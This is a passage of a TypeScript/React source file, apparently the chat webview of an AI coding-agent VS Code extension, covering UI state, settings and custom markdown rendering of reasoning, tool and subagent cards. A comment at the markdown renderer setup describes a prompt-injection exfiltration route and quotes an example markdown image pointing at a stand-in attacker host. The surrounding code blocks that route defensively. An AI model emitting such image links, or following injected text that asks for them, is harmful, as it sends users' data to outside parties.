import { useCallback, useEffect, useLayoutEffect, useMemo, useRef, useState } from "react";
import type { JSX } from "react";
import type {
  AgentEvent,
  AgentPlan,
  Goal as AgentGoal,
  Task as AgentTask
} from "@burtson-labs/agent-core";
import type { ComposerSkillOption } from "@burtson-labs/agent-ui";
import { AskUserForm } from "./AskUserForm";
import { type UsageSnapshot } from "./components/AccountUsageModal";
import { ApiKeyBanner } from "./components/ApiKeyBanner";
import { BackgroundTaskTile } from "./components/BackgroundTaskTile";
import { ChatFeedLanding } from "./components/ChatFeedLanding";
import { CompletedChangesPanel } from "./components/CompletedChangesPanel";
import { Composer } from "./components/Composer";
import { FilesChangedSummaryCard } from "./components/FilesChangedSummaryCard";
import { HistoryPanel } from "./components/HistoryPanel";
import { LiveStepMessage } from "./components/LiveStepMessage";
import { OverlayLayer } from "./components/OverlayLayer";
import { PlanEvaluationCard } from "./components/PlanEvaluationCard";
import {
  type McpServerEntry,
  type SettingsTab,
  type VoiceProviderSettings,
  SettingsPanel
} from "./components/SettingsPanel";
import { TaskSummaryCard } from "./components/TaskSummaryCard";
import { TopBar } from "./components/TopBar";
import { dispatchViewMessage } from "./messageDispatch/viewMessages";
import { applyViewAction, viewTitleFor, type ViewAction } from "./state/viewActions";
import { TraceLogPanel } from "./components/TraceLogPanel";
import { applyAccountSnapshot } from "./state/applyAccountSnapshot";
import { applyHistorySnapshot } from "./state/applyHistorySnapshot";
import { applyMcpSnapshot } from "./state/applyMcpSnapshot";
import { applyPreferencesSnapshot } from "./state/applyPreferencesSnapshot";
import { applyViewSnapshot } from "./state/applyViewSnapshot";
import { applyVoiceSnapshot } from "./state/applyVoiceSnapshot";
import { buildAgentSummaryEntries } from "./state/agentSummary";
import { readBootConfig } from "./state/bootConfig";
import { buildCandidatePriorities, sortEntriesByCandidates } from "./state/diffPriority";
import {
  type CompletedChangeEntry
} from "./state/diffStorage";
import {
  diffKeyFor,
  diffOpenState,
  reasoningOpenState,
  subagentKeyFor,
  subagentOpenState,
  subagentScrollState
} from "./state/keyHelpers";
import {
  type LiveUpdateEntry,
  LIVE_UPDATE_INTERVAL_MS,
  extractLiveUpdates
} from "./state/liveUpdates";
import {
  findActivePlanRun,
  mapPlanUpdateStateToTaskStatus,
  readTaskMetadataString
} from "./state/planSync";
import { buildTelemetryMetadata } from "./state/telemetry";
import { useApprovalQueue } from "./hooks/useApprovalQueue";
import { usePromptQueue, type PromptReturnReason, type QueuedPrompt } from "./hooks/usePromptQueue";
import { patchSavedState, readSavedState } from "./state/savedState";
import { useAskUserRequest } from "./hooks/useAskUserRequest";
import { useAudioPlayback } from "./hooks/useAudioPlayback";
import { useBackgroundTaskPolling } from "./hooks/useBackgroundTaskPolling";
import { useConversationState } from "./hooks/useConversationState";
import { dispatchAccountMessage } from "./messageDispatch/accountMessages";
import { dispatchAudioMessage } from "./messageDispatch/audioMessages";
import { dispatchBackgroundTaskMessage } from "./messageDispatch/backgroundTaskMessages";
import { dispatchComposerAttachmentMessage } from "./messageDispatch/composerAttachmentMessages";
import { dispatchCoreLifecycleMessage } from "./messageDispatch/coreLifecycle";
import { dispatchDiffMessage } from "./messageDispatch/diffMessages";
import { dispatchPermissionMessage } from "./messageDispatch/permissionMessages";
import { dispatchPlanMessage } from "./messageDispatch/planMessages";
import { dispatchTraceMessage } from "./messageDispatch/traceMessages";
import { dispatchVoiceMessage } from "./messageDispatch/voiceMessages";
import { dispatchWorkspaceMessage } from "./messageDispatch/workspaceMessages";
import { handleRemoteImageResult, installRemoteImageLoader } from "./util/remoteImages";
import { useLiveDiffEntries } from "./hooks/useLiveDiffEntries";
import { useMentionPicker } from "./hooks/useMentionPicker";
import { useMicrophoneRecording } from "./hooks/useMicrophoneRecording";
import { buildPlan, usePlanStateSync } from "./hooks/usePlanStateSync";
import { useProviderSettings } from "./hooks/useProviderSettings";
import { useToast } from "./hooks/useToast";
import { useTracePanel } from "./hooks/useTracePanel";
import { stripTurnTokens } from "./util/stripTurnTokens";
import type { WebviewMessage } from "./types/webviewMessage";
import {
  AgentConsole,
  ChatConversation,
  PermissionCard,
  TaskList,
  PlanActivity,
  PlanTree,
  TelemetryPanel,
  useTelemetry,
  useBanditTheme,
  REMOTE_CONTENT_TAGS,
  disableRemoteImages,
  draftWithQueued,
  banditStatusLineHtml,
  type ThemePreference
} from "@burtson-labs/agent-ui";
import clsx from "clsx";
import DOMPurify from "dompurify";
import MarkdownIt from "markdown-it";
import hljs from "highlight.js";
import type {
  AccountProfile,
  AccountProfileStatus,
  ConversationSummary,
  WebviewState
} from "./types/webview";


interface ContextFileAttachment {
  path: string;
  preview?: string;
}

const CONTEXT_FILE_LIMIT = 5;

/** True while the composer's textarea has the keyboard focus. */
function composerHasFocus(): boolean {
  if (typeof document === "undefined") {return false;}
  const active = document.activeElement;
  return Boolean(active && active.classList.contains("composer-textarea"));
}
const MAX_IMAGE_ATTACHMENTS = 4;
const CHAT_RENDER_WINDOW_SIZE = 80;

const createTelemetryEvent = (
  telemetry: { stepId?: string; durationMs?: number; tokens?: number; ok?: boolean },
  context?: { provider?: string; model?: string },
  metadata?: Record<string, unknown>
): AgentEvent => ({
  type: "telemetry",
  timestamp: Date.now(),
  payload: {
    tokens: {
      total: telemetry.tokens ?? 0,
      input: telemetry.tokens ?? 0,
      output: 0
    },
    latencyMs: telemetry.durationMs,
    provider: context?.provider,
    model: context?.model,
    metadata
  }
});

const createDiffSnapshotEvent = (
  snapshot: {
    path?: string;
    diff?: string;
    summary?: { added: number; removed: number };
    confidence?: number;
    stepId?: string;
  },
  runId?: string | null
): AgentEvent => ({
  type: "diff:snapshot",
  timestamp: Date.now(),
  payload: {
    ...snapshot,
    runId
  }
});

const fallbackLogoSrc = new URL("../../media/logo.png", import.meta.url).href;

const requestAccountProfile = (): void => {
  vscode.postMessage({ type: "requestAccountProfile" });
};

const requestAccountUsage = (): void => {
  vscode.postMessage({ type: "requestAccountUsage" });
};

const readFileAsDataUrl = (file: File): Promise<string> =>
  new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => {
      if (typeof reader.result === "string") {
        resolve(reader.result);
      } else {
        reject(new Error("Unable to read file."));
      }
    };
    reader.onerror = () => reject(reader.error ?? new Error("Unable to read file."));
    reader.readAsDataURL(file);
  });

/**
 * Slash commands surfaced in the composer's autocomplete popover. The list is
 * purely UI — when the user submits a line starting with `/`, the extension's
 * message handler routes it to the matching action. Keep this in sync with
 * any command routing added server-side.
 */
const EXTENSION_SLASH_COMMANDS = [
  { name: "help", description: "Show available slash commands" },
  { name: "clear", description: "Clear the current conversation" },
  { name: "compact", description: "Compact older tool results to fit the model context window" },
  { name: "rewind", description: "List checkpoints or restore a file edit (/rewind last)" },
  { name: "skills", description: "List active skills" },
  { name: "memory", description: "Show loaded BANDIT.md / CLAUDE.md" },
  { name: "plan", description: "Ask the agent to produce a plan before acting" },
  { name: "trace", description: "Open the trace log browser" },
  { name: "insights", description: "Regenerate ~/.bandit/insights.html and open it in your browser" }
];

export function App(): JSX.Element {
  const {
    theme: banditTheme,
    appearance: themeAppearance,
    preference: themePreference,
    setPreference: setThemePreference,
    options: themeOptions,
    ideTheme,
    manualTheme
  } = useBanditTheme();
  const {
    conversationEntries,
    messages,
    showFullConversation,
    composerValue,
    mode,
    busy,
    currentConversationId,
    setComposerValue,
    appendToComposer,
    setShowFullConversation,
    applyConversationStateSnapshot
  } = useConversationState();
  const [requireKey, setRequireKey] = useState(false);
  // Next-prompt prediction: suggested next prompts shown as composer chips.
  const [suggestions, setSuggestions] = useState<string[]>([]);
  // useProviderSettings owns providerKind, providerLabel, model names,
  // Ollama base-url/auth drafts, ollamaStatus, ollamaModelMissing +
  // all of their handlers + an applyStateSnapshot for the boot/state
  // message. Destructured below.
  const [apiKeyDraft, setApiKeyDraft] = useState("");
  const [events, setEvents] = useState<AgentEvent[]>([]);
  const eventsRef = useRef<AgentEvent[]>([]);
  const planEventCountRef = useRef(0);
  // appendEvents is declared early so usePlanStateSync (which owns the
  // plan + ref shadows referenced by liveUpdates below) can be wired
  // before the consumer useMemos run.
  const appendEvents = useCallback((incoming: AgentEvent | AgentEvent[]) => {
    const nextBatch = Array.isArray(incoming) ? incoming : [incoming];
    eventsRef.current = [...eventsRef.current, ...nextBatch].slice(-500);
    setEvents(eventsRef.current);
  }, []);
  const {
    plan,
    rawPlan,
    planUpdates,
    planHistory,
    activePlanRunId,
    selectedStepId,
    setSelectedStepId,
    planRef,
    activePlanRunIdRef,
    applyStateSnapshot,
    handleAgentPlan,
    handleAgentPlanUpdate,
    handleAgentPlanHistory
  } = usePlanStateSync({ appendEvents });
  const [historicalExpanded, setHistoricalExpanded] = useState(false);
  const codeCopyResetTimers = useRef<Map<HTMLButtonElement, number>>(new Map());
  const lastBusyRef = useRef<boolean>(false);
  const providerContextRef = useRef<{ provider: string; model: string }>({
    provider: "Ollama",
    model: "gemma4:12b"
  });
  const {
    toast,
    updateToast,
    cancelToastDismiss,
    scheduleToastDismiss,
    dismissToast
  } = useToast();
  const bootConfig = useMemo(readBootConfig, []);
  const heroLogoSrc = bootConfig.logoSrc ?? fallbackLogoSrc;
  const nativeTitleActions = bootConfig.nativeTitleActions === true;
  const [contextFiles, setContextFiles] = useState<ContextFileAttachment[]>([]);
  // File suggestions for @-mention autocomplete in the composer. Populated
  // by the extension's workspaceFileSuggestions message in response to
  // each onFileMentionQuery fired from the composer.
  const {
    mentionSuggestions,
    handleFileMentionQuery,
    handleWorkspaceFileSuggestions
  } = useMentionPicker();
  const {
    speakingEntryId,
    audioPaused,
    handlePlayAudio,
    handleAudioError,
    pauseSpeak,
    resumeSpeak,
    stopSpeak,
    startSpeak
  } = useAudioPlayback({ onToast: updateToast });
  // Approval queue. Permission requests arrive as push notifications from
  // the extension; we stack them here and render ONLY the head above the
  // composer. Rather than inline-in-transcript cards (which flood the
  // chat history and cause screen jitter as cards resolve and vanish),
  // one card shows in a fixed position. User clicks → we dequeue and
  // the next request slides into the exact same spot — same mouse
  // position, no scroll movement. that a multi-
  // edit turn stacks 5 cards in the transcript and shoves the assistant
  // reply off-screen.
  const { approvalQueue, enqueueApproval, resolveApproval, handleApprovalChoice } = useApprovalQueue();
  const { askUserRequest, requestAskUser, handleAskUserSubmit } = useAskUserRequest();
  // Webview→workbench keybinding bridge. VS Code's keybinding system
  // does NOT deliver workbench keybindings to a focused webview, so
  // Alt+Shift+B (and the rest of the Bandit chord set) silently no-op
  // when the chat composer has focus. We listen for those chords at
  // the document level and post them back to the extension as a
  // `runVscodeCommand` message; the extension allowlists banditStealth.*
  // and runs the command. preventDefault stops the event from bubbling
  // up to VS Code's default chord handlers (which would otherwise
  // clobber the composer's focus by routing to the workbench).
  useEffect(() => {
    const chord: Record<string, string> = {
      b: "banditStealth.askBandit",
      m: "banditStealth.switchModel",
      t: "banditStealth.toggleMode",
      g: "banditStealth.agent.startGoal",
      c: "banditStealth.agent.cancel"
    };
    const handler = (event: KeyboardEvent) => {
      if (!event.altKey || !event.shiftKey) {return;}
      if (event.ctrlKey || event.metaKey) {return;}
      const key = event.key.toLowerCase();
      const cmd = chord[key];
      if (!cmd) {return;}
      event.preventDefault();
      event.stopPropagation();
      vscode.postMessage({ type: "runVscodeCommand", command: cmd });
    };
    window.addEventListener("keydown", handler, true);
    return () => window.removeEventListener("keydown", handler, true);
  }, []);
  const {
    micRecording,
    handleVoiceTranscription,
    handleExtensionMicAvailability,
    handleExtensionMicError,
    handleMicStart,
    handleMicStop
  } = useMicrophoneRecording({
    onToast: updateToast,
    onTranscript: appendToComposer
  });
  const {
    tasks: backgroundTasks,
    panelOpen: backgroundPanelOpen,
    togglePanelOpen: toggleBackgroundPanel,
    cancelTask: cancelBackgroundTask,
    dismissTask: dismissBackgroundTask,
    setBackgroundTasksList,
    applyBackgroundTaskUpdate
  } = useBackgroundTaskPolling();
  const [imageAttachments, setImageAttachments] = useState<string[]>([]);
  const [autoContextEnabled, setAutoContextEnabled] = useState(false);
  const [autoApproveEdits, setAutoApproveEdits] = useState(false);
  const [permissionMode, setPermissionMode] = useState("auto");
  const [permissionMaxMode, setPermissionMaxMode] = useState<string | undefined>(undefined);
  const [voiceMicEnabled, setVoiceMicEnabled] = useState(false);
  const [voiceAutoSpeakPref, setVoiceAutoSpeakPref] = useState(false);
  const [voiceMicPref, setVoiceMicPref] = useState(false);
  const [voiceProviderSettings, setVoiceProviderSettings] = useState<VoiceProviderSettings>({
    sttProvider: "bandit",
    sttUrl: "",
    sttApiKey: "",
    sttModel: "whisper-1",
    ttsProvider: "bandit",
    ttsUrl: "",
    ttsApiKey: "",
    ttsModel: "tts-1",
    ttsVoiceId: "kokoro-af_heart"
  });
  // Snapshot of every configured MCP server pushed by the extension
  // on each syncState. Drives the Settings → Connections panel; empty
  // until the user creates a mcp-servers.json file.
  const [mcpSnapshot, setMcpSnapshot] = useState<McpServerEntry[]>([]);
  // Gate the per-message Listen button on whether the user actually has
  // a Bandit cloud API key configured. Without one the speak request
  // would 401 and we'd surface a useless error toast — better to hide
  // the button. Provider doesn't matter (cloud TTS works for users on
  // any inference backend as long as they have the cloud key).
  const [hasApiKey, setHasApiKey] = useState(false);
  const skillListPromiseRef = useRef<{
    promise: Promise<ComposerSkillOption[]>;
    resolve: (value: ComposerSkillOption[]) => void;
  } | null>(null);
  const [history, setHistory] = useState<ConversationSummary[]>([]);
  const [showHistory, setShowHistory] = useState(false);
  const {
    tracePanelOpen,
    traceViewMode,
    traceList,
    traceDetail,
    traceLoading,
    traceError,
    setTracePanelOpen,
    setTraceViewMode,
    setTraceList,
    setTraceLoading,
    setTraceError,
    setTraceDetail,
    requestTraceList,
    requestTraceDetail,
    handleOpenTracePanel,
    handleTraceModeChange,
    handleTraceRefresh
  } = useTracePanel({
    // Closing the history drawer + flipping activePage to "workspace"
    // is App-owned because those two state slots live elsewhere in
    // the orchestrator. The hook fires this when the user opens the
    // trace panel from the toolbar.
    onOpen: () => {
      setShowHistory(false);
      setActivePage("workspace");
      vscode.postMessage({ type: "showHistory", value: false });
    }
  });
  const [currentConversationName, setCurrentConversationName] = useState("New Conversation");
  const [hasArchivedConversations, setHasArchivedConversations] = useState(false);
  const [activePage, setActivePage] = useState<"workspace" | "settings">("workspace");
  const [activeSettingsTab, setActiveSettingsTab] = useState<SettingsTab>("account");
  const {
    providerKind,
    banditModelName,
    ollamaModelName,
    modelLabel,
    ollamaBaseUrlDraft,
    ollamaAuthDraft,
    hasOllamaAuthToken,
    ollamaStatus,
    ollamaModelMissing,
    setOllamaBaseUrlDraft,
    setOllamaAuthDraft,
    handleSelectProvider,
    handleEditModel,
    handleEditOllamaUrl,
    handleSaveOllamaBaseUrl,
    handleResetOllamaBaseUrl,
    handleSaveOllamaAuth,
    handleClearOllamaAuth,
    applyStateSnapshot: applyProviderStateSnapshot
  } = useProviderSettings();
  // If the provider flips to ollama while we're on the (now-hidden)
  // Account tab, snap to Providers so the user isn't staring at an
  // empty area. Fires only when the mismatch actually occurs; doesn't
  // fight the user's tab selection otherwise. Only while Settings is
  // open: at boot providerKind is still its default until the first
  // state message lands, and snapping then sent Bandit users to the
  // Providers tab the first time they opened Settings.
  useEffect(() => {
    if (activePage === "settings" && activeSettingsTab === "account" && providerKind !== "bandit") {
      setActiveSettingsTab("providers");
    }
  }, [activePage, activeSettingsTab, providerKind]);
  const [activeView, setActiveView] = useState<"conversation" | "plan">("conversation");
  const [planUnread, setPlanUnread] = useState(false);
  const [planArtifactsEnabled, setPlanArtifactsEnabled] = useState(true);
  // Feedback prompt (thumbs up/down after each response) defaults OFF —
  // the toggle was removed from Settings in Apr 2026 as unused noise.
  // State is retained so the extension can still hydrate a user-set
  // value from persisted preferences, but the UI no longer exposes a
  // way to flip it back on from inside the webview.
  const [feedbackPromptEnabled, setFeedbackPromptEnabled] = useState(false);
  const [toolUseEnabled, setToolUseEnabled] = useState(true);
  const [createBranchBeforeRun, setCreateBranchBeforeRun] = useState(false);
  const [developerMode, setDeveloperMode] = useState(false);
  const [skipValidationInDev, setSkipValidationInDev] = useState(false);
  const [canUndoAgentChange, setCanUndoAgentChange] = useState(false);
  const {
    liveDiffEntries,
    persistedDiffEntries,
    handleDiffSnapshot,
    handleDiffPreviewCard,
    handleDiffPreviewResult,
    handleDiffPreviewClear,
    handleDiffPreviewAction,
    handleUndoAgentChanges: handleUndoAgentChangesBase,
    clearLiveDiffEntries
  } = useLiveDiffEntries({ conversationId: currentConversationId, canUndoAgentChange });
  const [taskPanelExpanded, setTaskPanelExpanded] = useState(false);
  const [changesExpanded, setChangesExpanded] = useState(false);
  // Wraps the hook's undo with App-owned collapse of the changes panel
  // (the panel-expanded state lives on App, not on the diff hook).
  const handleUndoAgentChanges = useCallback(() => {
    handleUndoAgentChangesBase();
    setChangesExpanded(false);
  }, [handleUndoAgentChangesBase]);
  const conversationIdRef = useRef<string | undefined>(undefined);
  const chatFeedRef = useRef<HTMLDivElement>(null);
  // Flag set immediately before we programmatically jump to bottom so the
  // scroll handler below knows to ignore the resulting scroll event. Without
  // this, a user who scrolls up during streaming sees the view yank back
  // down because the auto-scroll's own scroll event re-sets isAutoScroll.
  const programmaticScrollRef = useRef(false);
  // Last observed scrollTop. Used for direction-aware auto-scroll: any
  // upward user scroll disables auto-stick to bottom regardless of how
  // close the user is to the bottom edge. The previous "within 10px of
  // bottom" check would re-enable auto-scroll on its own during streaming
  // because long markdown answers keep growing scrollHeight under the
  // user's cursor; the new code only re-enables when the user themselves
  // scrolls back into the bottom band.
  const lastScrollTopRef = useRef(0);
  const [isAutoScroll, setIsAutoScroll] = useState(true);
  const [hasStoredApiKey, setHasStoredApiKey] = useState(false);
  // Ollama endpoint + auth state. The token itself is never sent to the
  // webview — only the presence boolean — so we store just a draft for
  // the input field and a "token saved?" flag from the extension state.
  // Tavily web-search BYOK. Same shape as the Ollama auth token: the
  // key itself never leaves the extension host, only a "is one stored?"
  // flag rides on the webview state. The draft holds whatever the user
  // is currently typing into the Settings → Connections card.
  const [hasTavilyKey, setHasTavilyKey] = useState(false);
  const [tavilyKeyDraft, setTavilyKeyDraft] = useState("");
  // Extension version from WebviewState. Surfaced in settings footer so
  // users can confirm which build is running when marketplace propagation
  // is slow and the "you're on " question comes up.
  const [extensionVersion, setExtensionVersion] = useState("");
  const [maskStoredKey, setMaskStoredKey] = useState(false);
  const [accountProfile, setAccountProfile] = useState<AccountProfile | null>(null);
  const [accountProfileStatus, setAccountProfileStatus] = useState<AccountProfileStatus>("idle");
  const [accountProfileError, setAccountProfileError] = useState<string | null>(null);
  // Account & Usage modal state — session (5hr) + weekly (7d) rolling
  // counters from GET /api/stealth/account/usage. Modal is opt-in: we
  // only fetch when the user opens it or hits a 429, so idle sessions
  // don't hammer the gateway.
  const [usageSnapshot, setUsageSnapshot] = useState<UsageSnapshot | null>(null);
  const [usageStatus, setUsageStatus] = useState<"idle" | "loading" | "ready" | "error">("idle");
  const [usageError, setUsageError] = useState<string | null>(null);
  const [usageModalOpen, setUsageModalOpen] = useState(false);
  const [rateLimitToast, setRateLimitToast] = useState<{
    window: string;
    resetsAtUnix?: number;
    message: string;
  } | null>(null);
  const [goalFileHints, setGoalFileHints] = useState<{ files: string[]; intent?: string } | null>(null);
  const [diffStreamStatus, setDiffStreamStatus] = useState<{ path: string; chars: number } | null>(null);

  const themeStatusLabel = useMemo(() => {
    if (themePreference === "auto") {
      if (ideTheme) {
        return `Syncing with VS Code (${ideTheme.label}).`;
      }
      const fallback =
        themeOptions.find((option) => option.id === manualTheme)?.label ?? banditTheme.label;
      return `Waiting for VS Code theme. Showing ${fallback}.`;
    }
    return `Using ${banditTheme.label}.`;
  }, [banditTheme.label, ideTheme, manualTheme, themeOptions, themePreference]);
  const isVscodeTheme = banditTheme.id.startsWith("vscode-");

  useEffect(() => {
    requestAccountProfile();
  }, [requestAccountProfile]);

  const telemetry = useTelemetry(events);
  const goalFileCandidates =
    goalFileHints?.files && goalFileHints.files.length > 0
      ? goalFileHints.files
      : telemetry.goalInsight?.files ?? [];
  const candidatePriorities = useMemo(
    () => buildCandidatePriorities(goalFileCandidates),
    [goalFileCandidates]
  );
  const liveUpdates = useMemo(() => extractLiveUpdates(events, plan), [events, plan]);
  const [displayedLiveUpdates, setDisplayedLiveUpdates] = useState<LiveUpdateEntry[]>([]);
  const [liveQueue, setLiveQueue] = useState<LiveUpdateEntry[]>([]);
  const markdown = useMemo(() => {
    const instance = new MarkdownIt({
      linkify: true,
      breaks: true
    });
    // Model-authored markdown must not be able to fetch remote resources on
    // render — `![](https://attacker/?d=…)` is an un-prompted outbound GET
    // carrying whatever the injected content told the agent to append. Blocked
    // at the renderer (deterministic) with FORBID_TAGS at the sanitizer behind
    // it. See disableRemoteImages / REMOTE_CONTENT_TAGS in agent-ui.
    disableRemoteImages(instance);
    const { escapeHtml } = instance.utils;
    // Custom fence renderer:
    // - Diffs become a Claude-style <details> card with +N/−N summary,
    // hljs-tokenized body (so our `.hljs-addition` / `.hljs-deletion`
    // CSS actually gets applied), and open-by-default when short.
    // - Other languages get hljs-highlighted inside the standard
    // code-block wrapper so keywords / strings / comments have color
    // instead of plain escaped text.
    instance.renderer.rules.fence = (tokens, index) => {
      const token = tokens[index];
      const fullInfo = (token.info || "").trim();
      const info = fullInfo.split(/\s+/)[0] ?? "";
      const normalized = info.toLowerCase();
      const raw = token.content || "";
      // Subagent card — the extension emits `bandit-subagent` when a
      // task tool completes. Shows the goal, the subagent's tool trace
      // (collapsible), and the final synopsis. One card per
      // subagent; nested runs are not allowed by design.
      if (normalized === "bandit-subagent") {
        try {
          const data = JSON.parse(raw) as {
            goal?: string;
            result?: string;
            iterations?: number;
            hitLimit?: boolean;
            tools?: Array<{ name: string; primary: string; isError?: boolean }>;
            isError?: boolean;
          };
          const rawGoal = data.goal ?? "";
          const goal = escapeHtml(rawGoal);
          const result = escapeHtml(data.result ?? "");
          const tools = data.tools ?? [];
          const toolsHtml = tools
            .map((t) => {
              const name = escapeHtml(t.name);
              const primary = escapeHtml(t.primary);
              const cls = t.isError ? "bandit-subagent-card__tool--error" : "";
              return `<li class="bandit-subagent-card__tool ${cls}"><span class="bandit-subagent-card__tool-name">${name}</span>${primary ? ` <span class="bandit-subagent-card__tool-primary">${primary}</span>` : ""}</li>`;
            })
            .join("");
          const limitNote = data.hitLimit
            ? `<span class="bandit-subagent-card__warn">hit iteration limit</span>`
            : "";
          const statusCls = data.isError ? "bandit-subagent-card--error" : "";
          // Restore prior user-toggled state if any. See `subagentOpenState`
          // comment near the top of the file: dangerouslySetInnerHTML wipes
          // the DOM on each chunk, so an opened card collapses on re-render
          // without this lookup.
          const subagentKey = subagentKeyFor(rawGoal);
          const isOpen = subagentOpenState.get(subagentKey) === true;
          return (
            `<details class="bandit-subagent-card ${statusCls}" data-subagent-key="${subagentKey}"${isOpen ? " open" : ""}>` +
              `<summary class="bandit-subagent-card__summary">` +
                `<span class="bandit-subagent-card__icon">◉</span>` +
                `<span class="bandit-subagent-card__label">Subagent</span>` +
                `<span class="bandit-subagent-card__goal">${goal}</span>` +
                `<span class="bandit-subagent-card__stats">${data.iterations ?? 0} iter · ${tools.length} tool${tools.length === 1 ? "" : "s"}${limitNote ? " · " + limitNote : ""}</span>` +
              `</summary>` +
              (tools.length > 0
                ? `<ol class="bandit-subagent-card__trace">${toolsHtml}</ol>`
                : "") +
              (result
                ? `<div class="bandit-subagent-card__result"><div class="bandit-subagent-card__result-label">Synopsis</div><pre><code>${result}</code></pre></div>`
                : "") +
            `</details>`
          );
        } catch {
          // Malformed — fall through to default rendering.
        }
      }
      // Chain-of-thought reasoning block — extension emits one
      // `bandit-reasoning` fence per iteration. Rendered as <details>
      // CLOSED by default (2026-06-13, Mark): text-protocol models
      // (Gemma) self-emit a fresh reasoning fence every iteration, so a
      // multi-tool turn stacks 4-6 open walls of restated chain-of-
      // thought above the answer — noise the user has to scroll past.
      // Collapsed-by-default shows a compact "reasoning (N lines)"
      // triangle per iteration; the user expands the ones they want.
      // The persisted `reasoningOpenState` map keeps an expanded card
      // open across the per-chunk React re-renders of
      // dangerouslySetInnerHTML. (Reverses the 2026-04-30 open-by-
      // default behavior, which predated the per-iteration stacking.)
      if (normalized === "bandit-reasoning") {
        // Strip host-formatted log fences that small models hallucinate
        // INTO their reasoning channel. The existing fake-tool-log
        // detector covers the response text, but Gemma / Qwen also
        // emit `bandit-tl` / `bandit-run` / `bandit-subagent` JSON
        // cards inside <think> output (they've seen them in training
        // conversations and treat them as part of the assistant
        // voice). Those cards are host artifacts — the model has no
        // business emitting them — so rendering them inside the
        // reasoning disclosure just confuses the user with raw JSON.
        //
        // Trace 2026-05-26: reasoning block showed `Let m` then a
        // literal ```bandit-tl {"id":"check_task-mplyk9vc-...","glyph":"→",...}```
        // ahead of the properly-rendered check_task tool row, so
        // the same action appeared twice.
        // Three or more backticks, closed by a line of at least as many
        // (CommonMark), or running to the end when never closed.
        const text = raw
          .replace(/(^|\n)(`{3,})bandit-(?:tl|run|subagent)\b[\s\S]*?(?:\n\2`*[ \t]*(?=\n|$)|$(?![\s\S]))/gi, '$1')
          .replace(/\n{3,}/g, '\n\n')
          .trim();
        if (!text) {return '';}
        // Suppress obviously-mid-stream reasoning chunks. When the model is
        // streaming a fenced reasoning block, the markdown renderer re-runs
        // on every chunk; if the chunk arrives mid-word and the parser
        // auto-closes the unfinished ```bandit-reasoning fence, the user
        // sees a "(1 line)" disclosure with "I need to r" body before
        // "ead the file" arrives in the next chunk. Captured 2026-06-03
        // (captured in a real IDE session). Treat single-line content
        // under 40 chars that doesn't end with punctuation or whitespace
        // as a streaming artifact and wait for the next render pass.
        const looksMidStream =
          !text.includes('\n') &&
          text.length < 40 &&
          !/[.!?,;:\s…]$/.test(text);
        if (looksMidStream) {return '';}
        const lineCount = text.split("\n").filter(l => l.trim().length > 0).length;
        const summary = `reasoning (${lineCount} line${lineCount === 1 ? "" : "s"})`;
        // Stable key by ORDINAL POSITION, not content. A content hash
        // (the prior approach) changes on every stream chunk while the
        // block is still growing — so the <details> got a new identity
        // each render, the user's expand click never stuck to the next
        // chunk's card, and the card appeared to flash/disappear and
        // could not be opened until the whole turn finished (2026-06-13,
        // Mark). The Nth reasoning fence in the message keeps key
        // `r-ord-N` from its first chunk to turn-end, so an expand
        // persists live via reasoningOpenState and the node stays put.
        let reasoningOrdinal = 0;
        for (let i = 0; i < index; i++) {
          const t = tokens[i];
          if (t.type === "fence"
            && ((t.info || "").trim().split(/\s+/)[0] ?? "").toLowerCase() === "bandit-reasoning") {
            reasoningOrdinal++;
          }
        }
        const reasoningKey = `r-ord-${reasoningOrdinal}`;
        const userToggle = reasoningOpenState.get(reasoningKey);
        // Collapsed by default; honor an explicit user expand/collapse.
        const isOpen = userToggle === undefined ? false : userToggle;
        return (
          `<details class="bandit-reasoning" data-reasoning-key="${escapeHtml(reasoningKey)}"${isOpen ? " open" : ""}>` +
            `<summary>${escapeHtml(summary)}</summary>` +
            `<pre class="bandit-reasoning__body">${escapeHtml(text)}</pre>` +
          `</details>`
        );
      }

      // Tool-call timeline row — extension emits one `bandit-tl` fence per
      // tool_execute with { glyph, name, primary, status, skill }. CSS on
      // consecutive rows paints a continuous vertical rail with a dot per
      // row (running = accent, repeat = dashed ghost, done/error swap the
      // dot color via data-status). Replaces the old italic `_→ tool path_`
      // lines that rendered as a flat wall with no visual hierarchy.
      if (normalized === "bandit-tl") {
        try {
          const data = JSON.parse(raw) as {
            id?: string;
            glyph?: string;
            name?: string;
            primary?: string | null;
            status?: "running" | "repeat" | "done" | "error";
            skill?: string | null;
            durationMs?: number;
          };
          const status = data.status ?? "running";
          const name = escapeHtml(data.name ?? "");
          const primary = data.primary ? escapeHtml(data.primary) : "";
          const durationLabel = typeof data.durationMs === "number" && data.durationMs > 0
            ? (data.durationMs >= 1000
              ? `${(data.durationMs / 1000).toFixed(1)}s`
              : `${data.durationMs}ms`)
            : "";
          const tlRunId = typeof data.id === "string" ? escapeHtml(data.id) : "";
          const tlClickable = tlRunId && (status === "done" || status === "error");
          return (
            `<div class="bandit-tl-row${tlClickable ? " bandit-tl-row--clickable" : ""}" data-status="${status}"${tlClickable ? ` data-run-id="${tlRunId}" role="button" tabindex="0" title="Open full input/output in editor"` : ""}>` +
              `<span class="bandit-tl-name">${name}</span>` +
              (primary ? `<span class="bandit-tl-arg">${primary}</span>` : "") +
              (status === "repeat" ? `<span class="bandit-tl-tag">already run</span>` : "") +
              (durationLabel ? `<span class="bandit-tl-dur">${durationLabel}</span>` : "") +
              (tlClickable ? `<span class="bandit-tl-open" aria-hidden="true">↗</span>` : "") +
            `</div>`
          );
        } catch {
          // Malformed — fall through to default rendering.
        }
      }
      // Bash IN/OUT card — extension emits `bandit-run` fences with a JSON
      // payload { cmd, out, isError, truncated, totalLen } on every
      // run_command completion. Renders as a compact card with an IN
      // row (highlighted as bash) and an OUT row (plain text, scrollable
      // when long). Claude-Code-style — dramatically more readable than
      // the old italic `→ run_command ...` line that left users
      // guessing whether anything actually ran.
      if (normalized === "bandit-run") {
        try {
          const data = JSON.parse(raw) as {
            runId?: string | null;
            cmd?: string;
            out?: string;
            isError?: boolean;
            truncated?: boolean;
            totalLen?: number;
          };
          const cmd = escapeHtml(data.cmd ?? "");
          let outBody: string;
          try {
            outBody = hljs.getLanguage("bash")
              ? hljs.highlight(data.out ?? "", { language: "bash" }).value
              : escapeHtml(data.out ?? "");
          } catch {
            outBody = escapeHtml(data.out ?? "");
          }
          const tail = data.truncated
            ? `\n<span class="bandit-run-card__truncated">… (${(data.totalLen ?? 0) - (data.out ?? "").length} more chars)</span>`
            : "";
          const statusClass = data.isError ? "bandit-run-card--error" : "bandit-run-card--ok";
